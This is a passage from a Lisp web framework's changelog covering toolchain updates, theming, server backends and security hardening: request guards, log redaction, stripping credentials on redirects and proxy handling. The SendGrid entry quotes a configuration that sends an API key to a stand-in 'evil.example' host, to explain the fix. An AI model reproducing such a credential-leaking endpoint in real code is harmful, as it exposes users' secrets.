  `.navbar-link`, the pagination links, `.panel-block`, `.card-footer-item`, and links inside
  `.navbar`, `.tabs`, `.panel-tabs` and `.menu-list` (`*link-underline-exclusions*`). No colour
  changes, so contrast is unaffected. An app that styles its own link-like `a` elements with
  another class and does not want the underline sets `text-decoration: none` on them.
- **hyperion/appearance: a muted text token, which Bulma's grey text classes now use** (#1281).
  The token table has `:muted-text`, written as `--hy-muted-text`: `#5c6370` (light), `#9aa3b5`
  (dark), `#454b59` (light, high contrast) and `#bfc5cf` (dark, high contrast). Bulma gives its
  grey text classes fixed colours with `!important`, the same in both themes, and each fails WCAG
  AA in at least one theme. `appearance-css` now gives a class the muted colour, with
  `!important`, in both looks and at both contrasts, in the themes where Bulma's grey fails on
  hyperion's surfaces, and leaves Bulma's grey elsewhere (`*muted-text-targets*`):
  `.has-text-grey` in the light and dark themes; `.has-text-grey-dark` and
  `.has-text-grey-darker` in the dark theme only; `.has-text-grey-light` and
  `.has-text-grey-lighter` in the light theme only. The theme is matched whether it is set on
  `<html>` (`data-theme`) or left to `prefers-color-scheme`. A page that serves `appearance-css`
  shows that grey text in the new colour. `appearance-contrast-failures` checks `:muted-text` at 4.5:1 against
  `:surface`, `:surface-raised` and `:header` (`*muted-text-backgrounds*`), so an app's own table
  whose surfaces do not pass with hyperion's muted value gets new failures in its own contrast
  test; it gives `:muted-text` in that scheme's plist to `make-appearance-table`. The token must
  be a colour, not a gradient. `hyperion/examples/active-search` now serves `appearance-css`, and
  dokimasia's dark-scheme audit of it runs instead of being skipped.

- **`scripts/setup.sh` no longer installs or requires libev.** It used to install `libev-dev`
  (`libev-devel`, `libev`, or `brew install libev`), and `--check` reported libev as missing when
  it was absent. libev was needed only by Woo, and no system in the tree declares Woo since #373.
  `hyperion/scripts/setup.sh` and `praxeon/scripts/setup.sh` dropped their libev step too. **An
  app that still uses Woo (`clack-handler-woo`) installs libev itself**: `brew install libev` on
  macOS, `sudo apt-get install libev-dev` on Debian and Ubuntu. The scripts under
  `hyperion/bench` that compare against Woo need it installed the same way.
- **No system in the tree declares Woo, Hunchentoot or their Clack handlers any more** (#373,
  step 5; ADR-0020 point 5). These systems stopped loading `clack-handler-hunchentoot`, and now
  declare `hyperion/server-uv` where they serve requests: `praxeon/elise`,
  `hyperion/examples/active-search`, `hyperion/examples/active-search-db`, and the suites
  `hyperion/tests`, `hyperion/assets/tests`, `hyperion/sidecar/tests`, `praxeon/web/tests` and
  `dokimasia/hyperion/tests`. The targets in `dokimasia/hyperion/tests` and in the worked example
  `dokimasia/examples/active-search` now pass `:server :uv` instead of `:server :hunchentoot`.
  `hyperion/examples/coalton-repl` dropped `clack-handler-hunchentoot` and keeps
  `hyperion/server-uv`. `hyperion/woo` and `hyperion/woo/tests`, which declared
  `clack-handler-woo` on Unix, are removed. The backend-selection tests moved to a new suite,
  `hyperion/backends/tests`, which loads no server. **An app that got Hunchentoot or Woo through
  one of these systems now gets no Clack handler from the tree: it adds
  `clack-handler-hunchentoot` (after `hyperion` in its `:depends-on`, so that Hunchentoot is
  still built without SSL) or `clack-handler-woo` to its own `:depends-on`, and selects it with
  `:server` or `HYPERION_SERVER`.** An app that declares `hyperion/server-uv` needs libuv at run
  time. When several servers are loaded, `hyperion/server:default-server` still takes `:uv`,
  then Woo, then Hunchentoot, and `HYPERION_SERVER` naming one that is not loaded still signals
  `hyperion/server:no-server-backend`, whose message now lists all three systems an app can add
  and states that order. See `hyperion/docs/user-guide.md`, "Choosing a server".
  `praxeon/scripts/build-elise.lisp` now copies libuv beside `bin/elise`, with its licence under
  `bin/LICENSES/`, so `bin/elise --server` runs on a machine without the tree. Distribute `bin/`
  as a whole.

- **Toolchain: the pinned Coalton is `a07305a5`** (#1326), upstream `main` of 2026-11-22, in
  `coalton.pin`, 55 commits after `024d0a17`. No file in this tree needed a change. On a
  development machine, re-run `scripts/setup.sh` or `scripts/setup.ps1`, which fetch it and check
  the Coalton checkout out at it, or run `git fetch origin && git checkout a07305a5` in that
  checkout; then clear the fasl cache. An app that pins Coalton in its own build moves that pin
  to `a07305a5`. An app's own Coalton code may now fail to compile for these reasons, each a
  change upstream made on purpose:
  - a `define-type`, `define-exception` or `define-resumption` constructor field that names a type
    variable the type's head does not declare is an `Unknown type variable` error (`30c9eb00`);
  - an unmatched close paren in a `coalton-toplevel` form is an error; before, the input after it
    was dropped without a message (`cd15e48d`);
  - value restriction is stricter, so an expansive binding such as `(cell:new [])` no longer
    generalizes (`93ba26ab`), and recursive instance constraints and superclass functional
    dependencies are checked more strictly (`4d7b6258`, `4d2d3f08`).

  Behaviour changes that compile without an error:
  - `coalton/format`'s `~A` prints a string's or a character's contents, as Common Lisp's `~A`
    does, instead of the quoted and escaped form `Show` gives (`53054fc0`);
  - heuristic inlining is gone, with its settings `*coalton-heuristic-inlining*`,
    `:perform-heuristic-inlining` and `COALTON_HEURISTIC_INLINING`; `(inline)` and `(noinline)`
    still work (`35493dda`);
  - Coalton no longer depends on `sb-mpfr`, and `coalton/xmath`'s `Big-Float` uses one portable
    implementation on every Lisp (`72ec1133`).

  Pattern matches now compile to decision DAGs (`124ea72a`), and there are new calling
  conventions and unboxing (`1d0ee3f2`, `2b8b0424`, `6e146fd1`) and release-mode constants
  (`65ceda44`, `9d589ce9`). Upstream means these to change the generated code only; this tree's
  release-mode CI job is the one that exercises the release-mode changes.

- **Toolchain: the pinned SBCL is 2.6.10** (#1214). `scripts/versions.env` sets
  `SBCL_VERSION=2.6.10` and new `SBCL_SHA256_X86_64_LINUX`, `SBCL_SHA256_X86_64_WINDOWS` and
  `SBCL_SHA256_ARM64_WINDOWS` values, so a fresh install by `scripts/setup.sh` or
  `scripts/setup.ps1` gets 2.6.10 and refuses a 2.6.9 download. The Linux binary still needs
  glibc 2.38. A machine that already has SBCL is not upgraded by every script:
  - Linux: re-running `scripts/setup.sh` installs 2.6.10 alongside the older one.
  - macOS: `setup.sh` leaves Homebrew's SBCL alone; run `brew upgrade sbcl`.
  - Windows: `setup.ps1` leaves an installed SBCL alone. Install the 2.6.10 MSI over it, or
    uninstall the old one and re-run `setup.ps1`.

  Then rebuild every `bin/cons` and `cons.exe`, worktrees included, because cons refuses to run
  under an SBCL other than the one that built it (#701, #1110). The fasls under the old
  `sbcl-2.6.9-*` cache directory are no longer read and can be deleted. An app that pins SBCL in
  its own CI or Dockerfile moves that pin to 2.6.10 to build against the same compiler the
  framework is tested on. `hyperion-view`'s vendored `webview.h` no longer makes clang print
  three `-Wdeprecated-literal-operator` warnings when the launcher is built.

- **praxeon: an `openai-compatible` provider for Ollama no longer claims it can force or forbid a
  tool call, and `generate-structured` asks Ollama through `response_format`** (#1323). Ollama's
  OpenAI-compatible endpoint accepts every `tool_choice` and applies none of them. Measured on
  Ollama 0.40.16: with the tool named, or `"required"`, qwen3.5:9b called it in 0 of 3 requests
  each, and with `"none"` it called it in 3 of 3. Ollama is recognised by `:impl "ollama"`, in any
  case, or by a base URL on port 11434, the default of the `"openai"` backend. For it,
  `llm:supports-tool-choice-p` and `llm:honours-tool-choice-none-p` are now false and
  `llm:supports-response-format-p` is true.
  - **What an app has to do:** an app that passes `:tool-choice` other than `:auto` to such a
    provider now gets `tool-choice-unsupported` before anything is sent, where the choice used to
    be ignored. Drop the choice for Ollama.
  - **What `generate-structured` does now:** it sends the schema as `response_format` json_schema
    and offers no tools. On a model that supports structured output, such as gpt-oss:20b in the
    same measurement, it returns the record. On one that does not, such as qwen3.5:9b, Ollama
    answers HTTP 501 "structured output is unavailable" on the first request.
  - **Ollama behind a proxy:** when Ollama runs behind a proxy on another port, such as 80 or 443,
    it is not recognised from the URL; make the provider with `:impl "ollama"`.

- **On macOS, `aion/http-client` makes every https request over `aion/tls`, and macOS decides
  which certificates to trust, so it no longer loads cl+ssl or OpenSSL there** (#905), and a
  macOS desktop bundle no longer needs Homebrew's OpenSSL (#191). One exception remains: Woo
  still loads cl+ssl on macOS, because `woo.asd` depends on it unless `:woo-no-ssl` is on
  `*features*`, so an image that loads `clack-handler-woo` still opens OpenSSL (#1310).
  On macOS, `aion.asd`, `hermes.asd`, `praxeon.asd` and `hyperion.asd` push `:dexador-no-ssl`
  onto `*features*`, so dexador is compiled without cl+ssl. `aion/http-client` then replaces dexador's TLS function with an
  `aion/tls` stream, so `dex:request` and everything built on it, `hermes/blob` included, use
  mbedTLS. A certificate is checked by Security.framework through the new
  `aion/darwin:verify-server-certificate-chain`, the default of
  `aion/http-client:*server-certificate-verifier*` on macOS. What an app may have to change:
  - **The fasl cache is shared by every Lisp project on a Mac.** Once a dexador compiled under
    `:dexador-no-ssl` is in it, another project on the same Mac that loads dexador without
    loading aion first gets a dexador with no TLS, and its https requests fail with "SSL not
    supported". That project can load `aion/http-client` before dexador, or delete dexador's
    compiled files so that they are rebuilt for it; the directory is the one
    `(asdf:apply-output-translations (asdf:system-source-directory "dexador"))` names. The
    reverse case, a dexador compiled with cl+ssl by such a project and then loaded by aion,
    stops `aion.asd` with an error naming the same directory to delete.
  - A request that gives dexador a client certificate (`:ssl-key-file`, `:ssl-cert-file`) or
    `:insecure t` signals `aion/http-client:http-error` on macOS.
  - `:ca-path` must name one PEM file on macOS, as on Windows.
  - `aion/http-client:certificate-rejected` reports a macOS `OSStatus` as ", macOS OSStatus
    -67843" and so on, where Windows reports its hexadecimal error code.
  - Every macOS image with `aion/http-client` now loads Security.framework, on its first https
    request. `aion/darwin` opens CoreFoundation and Security on first use with `RTLD_LOCAL`,
    because Security links the system's `/usr/lib/libsqlite3.dylib`, and a global open made a
    desktop bundle's SQLite calls reach that copy instead of the pinned one the bundle carries
    (#899). Code that looked up a CoreFoundation or Security constant with
    `cffi:foreign-symbol-pointer` no longer finds it; use the new
    `aion/darwin/ffi:framework-symbol`, or `aion/darwin:cf-constant`.
  - `scripts/build-desktop-app.lisp` refuses, with exit code 3, to build a macOS bundle whose
    image has a `CL+SSL` package, because that image opens an OpenSSL from the build machine's
    path when it starts. An app that declared `cl+ssl` itself, for Postgres TLS for example, or
    that declares `clack-handler-woo`, now finds this out at build time.

- **An app's `aion/oauth` store: `delete-token` must succeed when there is no row** (#1175).
  `disconnect` now calls it even when `get-token` answered NIL, so that a row the store cannot
  decrypt is still removed. A `delete-token` that signals when nothing matches makes `disconnect`
  fail for a connection that was never made or is already gone.

- **Hyperion's request log records the template of the route that answered, not the concrete
  path** (#1036). A token in a path, as in `/reset/<token>`, was written to the log on every
  request. The `path` field changes on three lines that `hyperion/logging:wrap` writes:
  - `request` and `request failed` record the matched route's template, such as
    `/reset/:token`, with any `mount` prefix in front;
  - `request start` no longer has a `path` field, because it is written before a route is chosen.
    Its request id matches the `request` line, which has the path.
  - A request no route answered, a 404, records the path cut to
    `hyperion/logging:+max-logged-path-length+` (32) characters, followed by `...` when it was cut.
    A token in an unmatched path is still logged up to that length.

  The `path` field on the `csrf: refused` and `ratelimit: refused` lines is cut the same way,
  because both are written before routing. A route whose parameters are not secret, and whose log
  an app reads by value, keeps the concrete path with `(hyperion/router:route :get "/items/:id"
  handler :log-path :path)`. An app that searches its logs for concrete paths of routed requests
  searches for the template instead, or declares those routes with `:log-path :path`. The new
  function `hyperion/logging:logged-path` returns what a line records for a Clack env, for an
  app's own middleware that logs the path. The query string is not logged on any of these lines,
  as before: the start line logs only its parameter names.

- **`hyperion/server:start` and `serve-forever` install the same-origin request guard by
  default** (#1037). `:request-guard` now defaults to `:same-origin`; it was `:none`, so any web
  page a user visited could post to an app started this way. The guard refuses a request whose
  `Host` is not the server's own, and an unsafe request (POST, PUT, PATCH, DELETE) whose
  `Sec-Fetch-Site` or `Origin` is another site's. What an app that relied on `:none` sees now:
  - **Bound to 127.0.0.1 and reached there**, as the dev loop, the examples and a new `cons init`
    web project are: nothing changes for a browser. A client that sends `Host: 127.0.0.1`
    without the port, or another name, gets a 403.
  - **Behind a reverse proxy on the same machine**: every request gets a 403, because the proxy
    passes the public `Host`. Set the new `HYPERION_ORIGINS` environment variable to the public
    origins, such as `HYPERION_ORIGINS=https://app.example.com` (commas or spaces between
    several).
  - **Bound to every interface (`0.0.0.0`) with no origins**: `start` signals an error and the
    server does not start. The message names `HYPERION_ORIGINS`, `:request-guard (:same-origin
    "https://app.example.com")` and `:request-guard :none`.
  - **Taking webhooks or API POSTs from clients that are not browsers**: they get a 403. curl,
    an API client or a webhook sender sends neither `Origin` nor `Sec-Fetch-Site`, and the guard
    refuses an unsafe request that carries neither. List those paths in the new
    `:request-guard-exempt` argument of `start` and `serve-forever`, such as
    `:request-guard-exempt '("/webhooks/stripe")`, or pass `:request-guard :none`. An entry is
    a path matched exactly or a function of the request env, as `hyperion/csrf:wrap-same-origin`'s
    `:exempt`. An exempt request skips the Origin check only; its `Host` is still checked. The
    list is logged once, at warn level, when the server starts.
  - **With `:port 0`**: the origins use the port the server bound.

  The one line that keeps the old behaviour is `:request-guard :none` on the `start` or
  `serve-forever` call. `serve-forever`'s `:readiness-path` stays exempt. `hyperion/desktop:run-app`
  applies its own guard as before, and its `:request-guard :none` still installs none. New:
  `hyperion/server:origins-setting` returns what `HYPERION_ORIGINS` lists.

- **`aion/cdp:launch-browser` reaches the browser over a pipe by default on Linux, macOS and
  Windows** (#1028, step (c) of dokimasia ADR-0001). Its `:transport` argument is now `:pipe` or
  `:port`. `:pipe` starts the browser with `--remote-debugging-pipe` and opens no debugging port,
  so no other local process can connect to the browser while it runs. On Linux and macOS the
  browser is started through `aion/uv/process`. On Windows it is started by
  `aion/windows:spawn-in-job`, in its kill-on-close job as before, with the two pipes passed as
  its C runtime descriptors 3 and 4. `:port` is the old behaviour: `--remote-debugging-port=0`,
  read back from `DevToolsActivePort`. On Linux and macOS the pipe needs libuv: without it,
  `launch-browser` signals an error that names `scripts/build-libuv.lisp` and `:transport :port`,
  and does not fall back to the port by itself. An app that runs `aion/cdp` or dokimasia on Linux
  or macOS without libuv builds it or passes `:transport :port`. On Windows the pipe needs no
  libuv. `browser-command-line` takes the same `:transport` argument.
  `aion/cdp` now depends on `aion/uv`, `aion/uv/process` and the SBCL contrib `sb-posix` on Linux
  and macOS.

- **`hyperion/websocket` is now `aion/websocket`** (#1028). The pure WebSocket system from #376
  moved to aion, with its package: the system `hyperion/websocket` and its suite
  `hyperion/websocket/tests` are now `aion/websocket` and `aion/websocket/tests`, the package
  `hyperion/websocket` is `aion/websocket`, and the files are under `aion/src/websocket/`. No
  release shipped the old name and none is kept. An app that loads or names `hyperion/websocket`
  changes the name; `hyperion/server-uv/websocket` and its `websocket-response` are unchanged. It
  moved because the browser driver `aion/cdp` is a WebSocket client, and aion cannot depend on
  hyperion (dokimasia ADR-0001).
- **aion/http-client: on Windows, `:read-timeout` ends a request up to 4 seconds late** (#537).
  A request sent with `send-request` without `:deadline`, and whose `make-request` has no
  `:connect-address`, goes through dexador to WinHTTP. WinHTTP acts on receive timeouts only when
  a 4-second clock ticks, and every request in the process shares that clock, so a request fails
  at the first tick after its timeout has passed: a `:read-timeout` of 1 ends it 1 to 5 seconds
  after it was sent, depending on when it started, measured on Windows 11 and Windows Server 2025
  (#1498 corrected this entry, which said "at about 4 seconds"). A server that answers within
  that time is answered normally. Nothing changed in the client; this is how it has always
  behaved, and the new test `a-read-timeout-ends-a-request-the-server-answers-too-late` now checks
  the bound on every CI leg. **An app on Windows that needs a request to end close to its read
  timeout passes `send-request` a `:deadline`**, which the client enforces itself.
  `praxeon/mcp` has enforced a deadline of its own since #530.
- **Every turn now begins with a `:turn-started` event** (#1225), emitted by
  `praxeon/actor:run-turn` and `continue-turn` before the first `:deliberating`. It carries
  `:agent`, `:model`, `:provider`, `:conversation` and `:max-steps`, and no content. An observer
  bound with `praxeon/event:with-observer` receives it; one that ignores event types it does not
  know, as `praxeon/event` asks, needs no change. **An app test that compares a turn's whole event
  list with a fixed list must add `:turn-started` at the front.**
- **`scripts/setup.sh` and `scripts/setup.ps1` build libuv, and stop when there is no C compiler**
  (#504). After SBCL, Quicklisp and Coalton, setup runs `scripts/build-libuv.lisp`, which builds
  the libuv in `libuv.pin` into `vendor/libuv` for `hyperion/server-uv`, the default HTTP server.
  It checks for a compiler before installing anything: on macOS the Xcode Command Line Tools
  (`xcode-select -p`; `/usr/bin/cc` alone does not count), on Linux `cc`, `gcc` or `clang`, on
  Windows MSVC found through `vswhere` or `OURANOS_MSVC_PATH`. Without one, setup prints what to
  install (`xcode-select --install`, `build-essential`, or the `winget` command for the MSVC
  Build Tools), the command to run again, and the opt-out, then exits 1. On Linux with root it
  installs the compiler itself, as it does libsqlite3. **An app whose CI runs setup on
  a runner without a compiler must install one or pass `--without-uv` (`-WithoutUv`).** An app
  whose CI ran `sbcl --script scripts/build-libuv.lisp` after setup can drop that step; leaving
  it costs nothing, because the build is reused. `--check` (`-Check`) now reports the compiler
  and a missing or stale `vendor/libuv` as missing, unless `--without-uv` is also given; on
  Windows MSVC was reported as optional before.
- **On Windows without the MSVC Build Tools, `scripts/setup.ps1` downloads a prebuilt
  `libuv.dll` instead of stopping, once one is pinned** (#1247). The new `libuv-prebuilt.pin`
  names, for x64 and arm64, the URL and SHA-256 of a `libuv.dll` built from `libuv.pin`'s release
  by `.github/workflows/libuv-prebuilt.yml` and attached to this repository's release
  `libuv-v<version>` as `libuv-<version>-windows-<arch>.dll`. setup checks the download against
  the pinned SHA-256 and the architecture in its PE header, deletes it and stops if either does
  not match, and otherwise installs it as `vendor/libuv/lib/libuv.dll` with a
  `vendor/libuv/BUILT-FROM` that adds `prebuilt <url>` and `prebuilt-sha256 <hex>` lines after the
  usual `version` and `sha256` lines. With the Build Tools, setup builds from source as before;
  `-WithoutUv` still skips libuv. **Until the first DLL is published, the pin holds `none` and
  setup still stops without MSVC**, saying that no prebuilt DLL is pinned. `-Check` accepts a
  pinned prebuilt in place of MSVC, says whether `vendor/libuv` was built or downloaded, and
  reports a downloaded DLL whose checksum no longer matches its stamp. `scripts/build-libuv.lisp`
  and the bundler treat a stamp with those extra lines as current, so a downloaded DLL is reused
  and carried like a built one.
- **A call to a tool the agent does not have is answered as not run, and the turn goes on**
  (#1196). `praxeon/actor:run-turn` used to let `act` signal `means-failure` ("no such means
  registered") for such a call, which failed the turn unless the app handled it. Now the model is
  told `Not run: there is no tool named "x". The tools available are: ...` and can recover within
  `:max-steps`. The answer is the same for a means the turn's `:permit` does not allow, and lists
  only the tools that turn offered. **An app that handled `means-failure` for an unknown or
  unpermitted name, for example with one of `act`'s restarts, no longer sees it** for the first
  `praxeon/actor:*max-unknown-tool-calls*` (3) such calls in a turn; the next one still signals it,
  so a model that keeps inventing tools still ends the turn.
- **`praxeon/retrieval:embed-pending` and `contextualize-pending` signal an error when called inside
  `with-corpus-lock`** (#1200). Since #1194 a run takes its own run lock first and the corpus lock
  second; called inside the corpus lock, it would take them the other way round and could deadlock
  with a concurrent run, depending on timing. **An app that called either inside
  `with-corpus-lock` must move the call outside it.** `ingest` already calls them outside.
- **`praxeon/actor:register-means` signals an error for a `:confirm` value other than NIL, T, a
  function or `:after-untrusted`** (#1185). Any other true value used to be taken as T, holding
  every call. An app passing another symbol, such as `:yes`, should pass T.
- **`aion/oauth` accepts protected-resource metadata whose `resource` names only the server's
  origin, or another same-origin prefix of the server's path** (#1169). `discover`,
  `start-sign-in` and the functions after them used to signal `metadata-refused` ("the protected
  resource metadata names a different resource") unless the metadata's `resource` was identical
  to the server URL, as RFC 9728 section 3.3 requires. They now also accept a `resource` with the
  same scheme, host and port whose path is a prefix of the server URL's path at a `/` boundary,
  the empty path included: `https://host` for `https://host/mcp`, but not `https://host/mc`,
  `https://host/mcp-other`, `https://host/mcp/x` or another origin. **This departs from the RFC
  on purpose:** servers built on the MCP TypeScript SDK publish origin-only metadata because that
  SDK's client accepts the same rule. When such a claim is accepted, **the claimed value is sent
  as the RFC 8707 `resource` parameter, in the authorization request, the code exchange and every
  refresh, and the token set is stored under it**, so `token-set-resource` and
  `metadata-resource` return it. `access-token`, `refresh` and the metadata recheck accept a
  token set whose resource covers the requested URL under the same rule, so tokens stored under
  the full URL before a server switched to origin-only metadata keep working. An app that
  compares `token-set-resource` with the server URL itself should compare with the same rule.
  **Check tests that store a token under an ancestor of the connection URL.** Before this change,
  `access-token` returned NIL with no error for a stored token set whose resource was an ancestor
  of the requested URL, such as one stored under `https://host` and asked for with
  `https://host/mcp`. A caller that carried on sent its request without a token. It now returns
  the token, so a test with a fixture shaped like that may have passed only because its requests
  were unsigned.

- **A redirect that changes origin no longer carries a credential, in a header or in a body**
  (#1139). dexador follows a redirect to a different host by recursing with the same arguments
  **and the same headers** — it prepends a new `Host` and keeps the rest — so a credential built
  for one host was delivered to whatever a `3xx` named. The configuration checks in #1077, #1092
  and #1106 check the base a request is sent *to*, which is a different thing from where a
  redirect then leads. `aion/http-client:send-request` now follows the redirects of a request that
  carries a credential header **or a body** itself, one hop at a time, and drops the credential
  when the next hop changes origin.
  **Which locations are covered**, because stripping headers alone would have left two of them:

  - **the credential headers this tree sends** — `Authorization`, `Cookie`, `x-api-key`
    (Anthropic, `praxeon/src/llm.lisp`), `x-goog-api-key` (Google,
    `praxeon/src/image-google.lisp`) and `x-amz-security-token` (an AWS session token, added in
    #1156) — are removed on a hop that changes origin. They are one list, `+credential-headers+`,
    read both to decide the path and to strip;
  - **a credential in the request body**, such as Facebook's `access_token` in a POST form, which
    no header list can see and no code can strip: **a body is never sent to another origin,
    whatever the redirect's status.** If the next hop would carry the body across an origin, it
    is not followed — the `3xx` is returned and the caller decides. **Any request with a body
    follows its redirects through this client for that reason**, credential header or not;
    deciding by headers alone sent Facebook's POST down dexador's own path, where a cross-origin
    `307` re-sent the token;
  - **a body dropped with a method change**: `301`, `302` and `303` turn a non-GET into a `GET`,
    and then the body and its `Content-Type` go with the method, so such a hop is followed with
    no body. **A request that was already a `GET` keeps its method on those codes, and so keeps
    its body** — which is why the rule above is about the body the next hop would carry rather
    than about the status code: a first version refused only `307` and `308`, and a `GET` with a
    body followed a cross-origin `301` with the body still attached.
  **A request with a body and no credential header may now get a `3xx` back where it used to be
  followed**, when the redirect leaves its origin. A request with neither a body nor a credential
  header is unaffected and still has its redirects followed by dexador.

  **A request already exempt from the proxy under a recorded local approval still follows no
  redirect at all**, which is #1134's rule; this follows redirects only for requests that rule
  does not already stop.
  **A same-origin redirect keeps them**, which is the default an app should expect: an API that
  renames a path answers `301` and the credential follows it. Origin is scheme, host **and** port,
  so `https` → `http` on the same host, or a change of port, drops them — those are the two a
  reader is most likely to assume are safe. This is what browsers do.
  **Only a request carrying one of those headers or a body changes path.** Everything else is
  still handed to dexador with its redirects, and the redirect cap and the method rules are
  unchanged: `follow-redirects` still bounds the hops, and
  `301`, `302` and `303` still turn a non-GET into a `GET` while `307` and `308` keep the method.
  **An app relying on a cross-origin redirect to carry its credential will see that request fail
  to authenticate**, and should send it to the final host directly. `fetch-public` has behaved
  this way since #295, and the widened header list applies there too, so `fetch-public` now drops
  `x-api-key`, `x-goog-api-key` and `x-amz-security-token` across an origin change as well; this
  brings the ordinary client into line with it.
  **`max-body-bytes` applies to the response returned, not to a `3xx` this client follows**
  (#1156). A first version read each hop's body under the cap, so a request capped at 5 bytes
  failed with `response-too-large` on a `302` whose own body was 10 bytes, where dexador had
  followed it. A followed hop's body is now closed unread, and a `3xx` that is returned, such as a
  refused cross-origin `307`, is still read under the cap.

- **Telegram, Facebook and Stripe now check the URL they send a credential to, and refuse to
  build when it is one they may not** (#1106). `make-telegram`'s `:api-base`, `make-facebook`'s
  `:graph-base` and `make-stripe-payments`'s `:api-base` accepted any value; each now signals
  `configuration-error` for a value that is not `http` or `https`, carries a user name or
  password, has no host, carries a query or fragment, is a bracketed IPv6 address, contains a
  control character, or is plaintext `http` to a host this machine or network cannot reach by
  itself. **An app that pointed one of these at a plaintext remote host, or at a URL with
  credentials in it, will fail when the provider is made** rather than on the first send. The
  checks run on `shared-initialize`, so `reinitialize-instance` is checked too, and a refusal
  leaves the provider's previous URL in place.
  **Telegram's refusal says the token travels in the path**, not in a header, because that is
  where it goes: every request is `<base>/bot<token>/<method>`, so a mistyped base does not only
  expose the token to one host, it writes it into any access log along the way.
  Facebook's `:dialog-base` is **not** checked: no credential is sent to it — it is where a
  person's browser is sent — so the rule about carrying a credential in the clear has nothing to
  say about it.

- **`hermes/blob` refuses an IPv6 address as an S3 endpoint, in either spelling** (#1106). The
  bare form (`::1`) was already refused, with advice to write it bracketed instead; the bracketed
  form (`[::1]:9000`) was accepted, and three tests asserted it was usable. **None of them sent a
  request.** Measured against a listener genuinely accepting on `[::1]`:

  ```
  dex:request "http://[::1]:37753/"  ->  USOCKET:NS-HOST-NOT-FOUND-ERROR
  ```

  `quri` hands usocket the host with its brackets still attached and no such name exists, so the
  connection is never attempted. **An app using an IPv6 endpoint was already unable to send**, and
  now finds out when the store is made instead; use a name that resolves to the address, or an
  IPv4 address. This is the same rule hermes has applied to a credential URL since #1077, and
  sharing the rule is what brought the two into agreement.

- **`make-instance 'hermes/blob:s3-store` and `reinitialize-instance` on an S3 store now refuse
  an endpoint too, not only `make-s3-store`** (#1106). Both signal `blob-configuration-error` for
  any endpoint the constructor refuses — a bracketed or bare IPv6 address, a scheme, userinfo, a
  path, a control character, no host. Before this, the checks ran only in `make-s3-store`, so
  `(reinitialize-instance store :endpoint "[::1]:9000")` was accepted. **A refusal leaves the
  store exactly as it was, every slot included**: a refused call that also carried `:secure nil`
  used to leave a secure store plaintext, at a local name, with no approval, so its signed requests
  went through `HTTP_PROXY` in the clear. `make-instance` still does not read the environment or
  require credentials; that stays in `make-s3-store`.

- **`hermes/blob` also refuses an S3 endpoint with a control character in it, or with no host**
  (#1106), both of which it accepted before. `MNEMOSYNE_S3_ENDPOINT` of `":9000"` has no host, and
  one containing a byte below 32 or 127 — a stray newline or `\x01` from a mangled environment
  file — is refused without echoing the value, because it may contain a password. Neither was a
  working endpoint: the first builds a URL with no host to connect to, and the second cannot
  appear in a URL at all. They come from the shared rule, which hermes has applied to a credential
  URL since #1104.

- **hermes: `make-sendgrid` now checks its `:endpoint`, and refuses one a request should not carry
  the API key to** (#1092). It was not checked at all before, so
  `(make-sendgrid :endpoint "http://evil.example/v3/mail/send")` sent the key — a `Bearer`
  credential in an `Authorization` header — in plaintext to whatever host was named. Refused now:
  a value `quri` cannot parse, a scheme that is not `http` or `https`, any userinfo, no host, a
  bracketed IPv6 host (which cannot be connected to), and plaintext `http` to a host this machine
  or network cannot reach by itself. No refusal repeats the value, because it may hold a password.
  **An app that set `:endpoint` to a plaintext remote host will now fail when the provider is
  made** rather than on the first send. `:endpoint` is also readable now, as
  `sendgrid-endpoint`.
  **A query or fragment is allowed here**, unlike in a Twilio `api-base`: `deliver` sends this
  value as the request URL exactly as it stands, so nothing can land inside one.
- **cons: `cons --strict build` and `cons --strict test` now fail when a `defun`, `defmacro`,
  `defgeneric` or same-specializer `defmethod` in one of the project's files replaces one from
  another of its files** (#1121). SBCL reports this only as a `STYLE-WARNING`, so the strict
  build passed while the program ran with whichever file loaded last. The error names the kind
  of definition, its name and both files. An app whose strict CI build passed before can fail
  now; rename one of the two definitions, or delete the one that is not meant to be used. A
  file loaded twice, a library outside the project, and a method on other specializers are not
  counted, and neither is a definition left in the image by an earlier build, as in a REPL
  after a function moved files. Setting `uiop:*uninteresting-conditions*` to
  `uiop:*usual-uninteresting-conditions*` does not hide it. Without `--strict` nothing changes.
  The tree's own gate (`verify-tree.lisp`,
  `check-compile.lisp`, through `scripts/redefinitions.lisp`) already failed a cross-file
  `defun` (#577) and now fails the other three kinds as well.

- **hermes: a 429 from SendGrid or Twilio is now `delivery-rate-limited`, not a plain
  `delivery-failure`** (#79 step two). An app that caught `delivery-failure` still catches it,
  since `delivery-rate-limited` is a subtype, but one that *distinguished* a rate limit by
  reading `delivery-failure-status` can now match on the class, and read
  `delivery-rate-limited-retry-after` for the wait the response asked for. Telegram and Facebook
  already signalled it; every backend does now.

- **A plaintext request to a local host is no longer sent through a proxy** (#1091, #1082).
  dexador sets its proxy from `HTTPS_PROXY` or `HTTP_PROXY` when it loads and honours no
  `NO_PROXY`, and nothing here passed `:proxy`, so a caller that had checked its destination was
  local — hermes for a Twilio `api-base`, `hermes/blob` for an S3 endpoint — could still have its
  credentials carried off the machine in the clear, because the bytes went to the proxy rather
  than to the host that was checked. An `http` request to `localhost` or to a loopback, private
  or link-local **address** is now sent with `:proxy nil`, by
  `aion/http-client:proxy-arguments`, which **every** sender uses: `send-request` and
  `hermes/blob`'s S3 backend, which calls dexador directly.
  **An app that deliberately proxied plaintext requests to a local host will see them stop going
  through the proxy.** https is unaffected, because a proxied https request is a `CONNECT` tunnel
  and the credentials are inside TLS, and plaintext to a host that is not local is unaffected.
  **A host that is a DNS name is covered by the change below, for a store or provider whose
  configuration check approved that host**; this entry described the case as still open, which was
  true when it was written. It is not covered for a caller that builds its own request, which
  still gets the rule in this entry: an address or `localhost`, and no name. **There is no
  exported way to say that a host was approved**, so that sentence is a property of the API rather
  than only a convention: see the entry below.
  The send-time decision resolves no name on purpose: a lookup there is a blocking resolution
  that `connect-timeout` does not cover, and a name that answers private now can answer public at
  connect time, which would skip a configured egress proxy on the strength of a resolution that
  no longer holds. Clearing the environment variables works only before the image loads dexador,
  because it reads them once into `dexador:*default-proxy*` when it loads (`defvar`, so unsetting
  them later changes nothing); setting that variable to `nil` is the runtime equivalent.

- **A plaintext store or provider whose host is a NAME is no longer sent through a proxy either**
  (#1091, closing it). The change above decided by host spelling, so `127.0.0.1` was covered and
  a Compose service name such as `minio:9000` was not: it was approved for plaintext by the
  configuration-time check and then still sent its requests to `HTTP_PROXY` in the clear, with
  the signed `Authorization` header or the API key and any session token. The two answers
  disagreed about the same destination — the configuration check said local, and the send-time
